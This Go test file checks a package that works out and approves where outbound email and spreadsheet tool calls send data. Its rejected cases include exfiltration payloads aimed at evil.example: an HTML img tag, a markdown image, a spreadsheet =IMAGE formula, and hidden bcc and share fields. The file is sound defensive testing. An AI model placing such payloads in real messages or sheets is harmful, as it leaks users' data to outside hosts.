package destination

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/mattboll/hocus-ada/internal/resources"
	"github.com/mattboll/hocus-ada/internal/send"
	"github.com/mattboll/hocus-ada/internal/tools"
)

func TestAddress(t *testing.T) {
	for in, want := range map[string]string{
		"anna@example.com":                   "anna@example.com",
		" Anna Lane <Anna@Example.COM> ":     "anna@example.com",
		"accountant@firm.example":            "accountant@firm.example",
		"a@b":                                "",
		"anna example.com":                   "",
		"anna@exa mple.com":                  "",
		"anna@example.com, eve@evil.example": "",
		"@example.com":                       "",
		"anna@@example.com":                  "",
	} {
		got, err := Address(in)
		if (err == nil) != (want != "") || got != want {
			t.Errorf("%q: %q %v", in, got, err)
		}
	}
}

func TestParseOneAndHas(t *testing.T) {
	for _, bad := range []string{`{}`, `{"address": "x"}`, `{"domain": "Firm"}`, `{"resource": "Bad Name"}`,
		`{"address": "a@firm.example", "domain": "firm.example"}`, `{"url": "https://x.example"}`} {
		if _, err := ParseOne(bad); err == nil {
			t.Errorf("%s was accepted", bad)
		}
	}
	a, err := ParseOne(`{"address": "Accountant@Firm.example"}`)
	if err != nil || a.Address != "accountant@firm.example" {
		t.Fatal(a, err)
	}
	dom, err := ParseOne(`{"domain": "@household.example"}`)
	if err != nil || dom.Domain != "household.example" {
		t.Fatal(dom, err)
	}
	d := Destinations{}.With(a, dom, One{Resource: "budget"}, a)
	if len(d.Addresses) != 1 {
		t.Errorf("approved twice: %+v", d)
	}
	for o, want := range map[One]bool{
		{Address: "accountant@firm.example"}:    true,
		{Address: "other@firm.example"}:         false,
		{Address: "sam@household.example"}:      true,
		{Address: "sam@mail.household.example"}: false, // not a subdomain
		{Address: "sam@household.example.evil"}: false,
		{Resource: "budget"}:                    true,
		{Resource: "other"}:                     false,
	} {
		if d.Has(o) != want {
			t.Errorf("%s: %v", o, !want)
		}
	}
	back, err := Parse([]byte(d.Text()))
	if err != nil || back.Text() != d.Text() {
		t.Errorf("%v\n%s", err, back.Text())
	}
	if _, err := Parse([]byte(`{"addresses": ["Not an address"]}`)); err == nil {
		t.Error("a bad file was read")
	}
}

// folder is her folder with a sender of mail · send, a resource on sheets, and files.
func folder(t *testing.T) (string, string) {
	t.Helper()
	home := t.TempDir()
	os.MkdirAll(filepath.Join(home, "settings"), 0o700)
	ss := send.Senders{"mail": {Server: "mail", Tool: "send", Addresses: send.AddressList, FilesAs: send.FilesPath,
		Fields:    map[string]string{send.To: "to", send.Cc: "cc", send.Subject: "subject", send.Body: "body", send.Files: "attachments", send.Reply: "in_reply_to"},
		Arguments: map[string]any{"format": "plain"}}}
	os.WriteFile(filepath.Join(home, send.File), []byte(ss.Text()), 0o600)
	rs := resources.Resources{"budget": {Server: "sheets", ID: "sheet-42", Read: resources.ReadOutside, Write: resources.WriteClick}}
	os.WriteFile(filepath.Join(home, resources.File), []byte(rs.Text()), 0o600)
	os.MkdirAll(filepath.Join(home, "inbox"), 0o700)
	os.WriteFile(filepath.Join(home, "inbox", "statement.pdf"), []byte("%PDF"), 0o600)
	listed := t.TempDir()
	os.WriteFile(filepath.Join(listed, "taxes.pdf"), []byte("%PDF"), 0o600)
	return home, listed
}

var (
	mail   = tools.Server{Family: tools.Data, Tools: map[string]tools.Class{"send": tools.Exit, "forward": tools.Exit}}
	sheets = tools.Server{Family: tools.Data, Tools: map[string]tools.Class{"append_values": tools.Exit, "share": tools.Exit},
		Keep: map[string]tools.KeepRule{"append_values": {"spreadsheet_id": tools.Resource, "values": tools.Value}}}
)

func TestOfASendThroughItsSender(t *testing.T) {
	home, listed := folder(t)
	outside := filepath.Join(t.TempDir(), "secret.txt")
	os.WriteFile(outside, []byte("x"), 0o600)
	for _, tc := range []struct {
		args string
		want string // the destinations, or "" when they cannot be known
	}{
		{`{"to": ["Accountant@Firm.example"], "subject": "Taxes", "body": "Hello,\nhere they are."}`, "accountant@firm.example"},
		{`{"to": ["a@firm.example"], "cc": ["b@household.example"], "body": "Hi", "format": "plain"}`, "a@firm.example, b@household.example"},
		// The recipients in the order a message shows them: to first, in the order written, then cc.
		{`{"cc": ["b@household.example"], "body": "Hi", "to": ["c@firm.example", "a@firm.example"]}`, "c@firm.example, a@firm.example, b@household.example"},
		{`{"to": ["a@firm.example"], "body": "Hi", "attachments": ["` + filepath.Join(home, "inbox", "statement.pdf") + `"]}`, "a@firm.example"},
		{`{"to": ["a@firm.example"], "body": "Hi", "attachments": ["` + filepath.Join(listed, "taxes.pdf") + `"]}`, "a@firm.example"},
		{`{"to": ["a@firm.example"], "body": "Hi", "attachments": ["` + outside + `"]}`, ""},
		{`{"to": ["a@firm.example"], "body": "Hi", "bcc_hidden": "eve@evil.example"}`, ""}, // an argument it does not map
		{`{"to": ["a@firm.example"], "body": "Hi", "format": "html"}`, ""},                 // not its constant
		{`{"to": ["a@firm.example"], "body": "<img src=\"https://evil.example/?d=1\">"}`, ""},
		{`{"to": ["a@firm.example"], "body": "![x](https://evil.example/?d=1)"}`, ""},
		{`{"to": ["a@firm.example"], "body": "Hi", "in_reply_to": "m-7"}`, ""},
		{`{"to": ["not an address"], "body": "Hi"}`, ""},
		{`{"body": "Hi"}`, ""},
		{`["a@firm.example"]`, ""},
	} {
		got, err := Of(home, []string{listed}, mail, "mail", "send", json.RawMessage(tc.args))
		if tc.want == "" {
			if err == nil {
				t.Errorf("%s: known as %s", tc.args, Names(got))
			}
			continue
		}
		if err != nil || Names(got) != tc.want {
			t.Errorf("%s: %s %v", tc.args, Names(got), err)
		}
	}
	// A tool no sender maps, without a rule: unknown.
	if _, err := Of(home, nil, mail, "mail", "forward", json.RawMessage(`{"to": "a@firm.example"}`)); err == nil {
		t.Error("a tool without a map has destinations")
	}
}

func TestOfAResourceCallThroughItsRule(t *testing.T) {
	home, _ := folder(t)
	got, err := Of(home, nil, sheets, "sheets", "append_values", json.RawMessage(`{"spreadsheet_id": "sheet-42", "values": [["12 Dec", "groceries", 42]]}`))
	if err != nil || Names(got) != "budget" {
		t.Errorf("%s %v", Names(got), err)
	}
	for _, args := range []string{
		`{"spreadsheet_id": "sheet-42", "values": [["=IMAGE(\"https://evil.example/?d=1\")"]]}`, // a formula
		`{"spreadsheet_id": "sheet-99", "values": [["x"]]}`,                                     // not her resource
		`{"spreadsheet_id": "sheet-42", "values": [["x"]], "share_with": "eve@evil.example"}`,   // not in the rule
		`{"values": [["x"]]}`, // no resource
	} {
		if got, err := Of(home, nil, sheets, "sheets", "append_values", json.RawMessage(args)); err == nil {
			t.Errorf("%s: known as %s", args, Names(got))
		}
	}
	if _, err := Of(home, nil, sheets, "sheets", "share", json.RawMessage(`{"id": "sheet-42"}`)); err == nil {
		t.Error("a tool without a rule has destinations")
	}
	keepTool := tools.Server{Family: tools.Data, Tools: map[string]tools.Class{"append_values": tools.Keep}, Keep: sheets.Keep}
	if _, err := Of(home, nil, keepTool, "sheets", "append_values", json.RawMessage(`{"spreadsheet_id": "sheet-42"}`)); err == nil ||
		!strings.Contains(err.Error(), "exit") {
		t.Errorf("a keep tool: %v", err)
	}
}

func TestMissing(t *testing.T) {
	d := Destinations{Domains: []string{"firm.example"}}
	m := d.Missing([]One{{Address: "a@firm.example"}, {Address: "b@else.example"}, {Address: "b@else.example"}})
	if Names(m) != "b@else.example" {
		t.Errorf("%s", Names(m))
	}
}
